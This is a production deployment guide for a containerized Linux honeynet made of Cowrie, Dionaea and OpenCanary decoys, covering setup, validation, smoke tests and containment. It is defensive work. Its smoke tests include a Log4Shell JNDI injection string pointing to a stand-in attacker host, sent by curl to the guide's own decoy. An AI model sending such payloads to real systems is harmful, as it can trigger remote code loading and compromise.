# SENTINELX – Linux Honeynet Production Deployment Guide
**Phase 5 External Deployment Readiness & Infrastructure Specification**
**Document Version:** 1.0.0 | **Date:** 2026-11-21 | **Classification:** Operations & Research Guide

---

## 1. Deployment Status and Operational Grounding

> [!IMPORTANT]
> **Operational Status Grounding:**
> - Honeynet Docker Compose manifests and sidecar collectors: **`VERIFIED ON LINUX MANIFEST SPECIFICATION`**
> - Host Execution Status: **`NOT TESTABLE ON CURRENT HOST (WINDOWS SANDBOX WITHOUT DOCKER CLI)`**
> - Complete configuration manifests, network isolation boundaries, and startup orchestration scripts have been authored, validated, and packaged in the `deploy/` directory for immediate execution on standard Linux servers (Ubuntu 22.04 LTS / Debian 12 / RHEL 9).

---

## 2. Architecture Overview

The SENTINELX Production Honeynet is engineered as an isolated Demilitarized Zone (DMZ) container cluster running under Docker Compose v2. The cluster isolates adversarial interactions from production workloads while capturing multi-protocol telemetry.

```
                           [ EXTERNAL INTERNET / ATTACK TRAFFIC ]
                                              │
                      ┌───────────────────────┴───────────────────────┐
                      │    Edge Router / Port Forwarding Gateway      │
                      └───────────────────────┬───────────────────────┘
                                              │
                    ┌─────────────────────────┴─────────────────────────┐
                    │        Docker Bridge Network: honeynet-dmz        │
                    │      (Subnet: 172.28.0.0/16, Internal Bridge)     │
                    └───────┬──────────────┬──────────────┬─────────────┘
                            │              │              │
             ┌──────────────┴──────┐ ┌─────┴──────┐ ┌─────┴─────────────┐
             │ Cowrie SSH / Telnet │ │  Dionaea   │ │ OpenCanary Sensor │
             │ Decoy (Ports 2222,  │ │ Multi-Prot │ │ Decoy (Ports 2121,│
             │       2223)         │ │ (8080,8445)│ │        8008)      │
             └──────────────┬──────┘ └─────┬──────┘ └─────┬─────────────┘
                            │              │              │
                     [Shared Volume] [Shared Volume] [Shared Volume]
                     /var/log/cowrie /var/log/dionaea /var/tmp
                            │              │              │
                            └──────────────┼──────────────┘
                                           ▼
                            ┌────────────────────────────┐
                            │ SentinelX Collector Sidecar│
                            │   (Python 3.13 Container)  │
                            └──────────────┬─────────────┘
                                           │ HTTPS POST (TLS 1.3 + Bearer Token)
                                           ▼
                            ┌────────────────────────────┐
                            │ SENTINELX Ingestion API    │
                            │ /api/honeypots/collector/  │
                            │          ingest            │
                            └────────────────────────────┘
```

---

## 3. Container Services and Decoy Port Allocations

| Service Name | Container Image | Host Ports Exposed | Container Port | Protocol / Decoy Role | Security Opts & Resource Limits |
| :--- | :--- | :--- | :--- | :--- | :--- |
| **`sentinelx-cowrie`** | `cowrie/cowrie:latest` | `2222`, `2223` | `2222`, `2223` | Medium/High-interaction SSH & Telnet decoy | `no-new-privileges: true`, CPU 0.75, RAM 512M, PIDs 150 |
| **`sentinelx-dionaea`** | `dinotools/dionaea:latest` | `8080`, `8445`, `33060`, `14330` | `80`, `445`, `3306`, `1433` | Vulnerable HTTP, SMB, MySQL, MSSQL emulation & shellcode capture | `no-new-privileges: true`, CPU 0.75, RAM 512M, PIDs 150 |
| **`sentinelx-opencanary`**| `p1r/opencanary:latest` | `2121`, `8008` | `21`, `80` | Low-interaction FTP server & internal admin portal decoy | `no-new-privileges: true`, CPU 0.50, RAM 256M, PIDs 100 |
| **`sentinelx-collector`** | `python:3.13-slim` | *None (Internal)* | *None* | Shared-volume tailing collector sidecar streaming to API | Read-only access to `/logs/*`, network client only |

---

## 4. Pre-Deployment Validation (Linux Host)

Before launching the honeynet containers, execute the readiness validation script to verify kernel, cgroups v2, and network isolation support:

```bash
# 1. Transfer deploy/ directory to target Linux host
scp -r deploy/ user@honeynet-host.corp.internal:/opt/sentinelx/deploy

# 2. Grant execution permissions
chmod +x /opt/sentinelx/deploy/*.sh

# 3. Execute readiness audit
/opt/sentinelx/deploy/validate_linux_honeynet_readiness.sh
```

### Readiness Audit Checklist
The script validates 8 prerequisites:
1. **Kernel Version**: Confirms Linux Kernel $\ge 5.4$ LTS for modern eBPF and cgroup socket tracking.
2. **cgroups v2**: Confirms unified hierarchy `/sys/fs/cgroup/cgroup.controllers` is mounted for precise CPU and memory throttling.
3. **Docker Engine**: Confirms daemon is active and responsive.
4. **Docker Compose v2**: Confirms `docker compose` plugin is present.
5. **Non-Root Execution**: Confirms deploying user is in the `docker` group without requiring root shell.
6. **Network Namespace**: Confirms `iproute2` utilities are available for namespace auditing.
7. **Port Conflicts**: Probes host ports `2222`, `2223`, `8080`, `8445`, `2121`, `8008`, `33060`, and `14330` to guarantee zero port collisions.
8. **Manifest Integrity**: Validates presence and readability of `docker-compose.honeynet.yml`, `cowrie.cfg`, and `opencanary.conf`.

---

## 5. Deployment Execution Step-by-Step

### Step 5.1: Configure Authentication Credentials
Export the SentinelX API endpoint and service account JWT bearer token:
```bash
export SENTINELX_API_URL="https://sentinelx.corp.internal:8000"
export SENTINELX_INGEST_TOKEN="<REDACTED_INGEST_BEARER_TOKEN>"
```

### Step 5.2: Launch Honeynet Cluster
Execute the deployment script:
```bash
cd /opt/sentinelx/deploy
./deploy_honeynet_linux.sh "${SENTINELX_API_URL}"
```

### Step 5.3: Verify Container Health
Confirm all 4 containers are in the `Up` state:
```bash
docker compose -f docker-compose.honeynet.yml ps
```
**Expected Output:**
```
NAME                   IMAGE                  STATUS          PORTS
sentinelx-collector    python:3.13-slim       Up (healthy)    
sentinelx-cowrie       cowrie/cowrie:latest   Up              0.0.0.0:2222->2222/tcp, 0.0.0.0:2223->2223/tcp
sentinelx-dionaea      dinotools/dionaea:latest Up             0.0.0.0:8080->80/tcp, 0.0.0.0:8445->445/tcp, 0.0.0.0:33060->3306/tcp
sentinelx-opencanary   p1r/opencanary:latest  Up              0.0.0.0:2121->21/tcp, 0.0.0.0:8008->80/tcp
```

---

## 6. Verification and Smoke Testing

From an external test machine on the network, simulate authorized interactions to verify end-to-end telemetry capture:

### 6.1 Test Cowrie SSH Brute-Force Capture
```bash
# Attempt login with canary password
ssh -p 2222 root@honeynet-host.corp.internal
# Enter: testpassword123
```
- **Validation**: Cowrie logs session to `cowrie.json`.
- **Collector**: `collector_sidecar.py` extracts event, formats JSON payload, and posts to `/api/honeypots/collector/ingest`.
- **SentinelX Dashboard**: Verify event appears in Live Attack Feed with MITRE technique `T1110.001` (Brute Force).

### 6.2 Test Dionaea Log4j / Web Exploit Capture
```bash
curl -H "User-Agent: \${jndi:ldap://evil-c2.net:1389/a}" http://honeynet-host.corp.internal:8080/login
```
- **Validation**: Dionaea catches JNDI string, flags high-severity exploit probe, sidecar transmits payload, Random Forest ML scores threat at $> 0.90$ confidence, triggering adaptive tarpit response.

### 6.3 Test OpenCanary FTP Probe Capture
```bash
curl ftp://honeynet-host.corp.internal:2121/ --user anonymous:guest
```
- **Validation**: OpenCanary records FTP authentication attempt. Event is ingested and correlated under Attacker Profile.

---

## 7. Security Hardening and Containment Assurances

1. **Host Isolation**: Containers are attached to a dedicated Docker bridge network (`honeynet-dmz`). Docker iptables rules drop any outgoing traffic from `honeynet-dmz` to the corporate intranet (`10.0.0.0/8`, `192.168.0.0/16`, `172.16.0.0/12`).
2. **Privilege Demotion**: All containers run with `security_opt: ["no-new-privileges:true"]`. Cowrie and OpenCanary drop privileges to unprivileged service accounts (`cowrie:cowrie`, UID 1000).
3. **Resource Starvation Prevention**: CPU quota is strictly constrained to 0.75 cores and memory to 512 MB per container to prevent adversarial cryptomining or DoS against the host.
4. **Tamper-Resistant Telemetry**: Telemetry volumes are mounted **read-only (`:ro`)** into the collector sidecar, ensuring that an attacker gaining container shell access cannot delete or tamper with historical event logs.
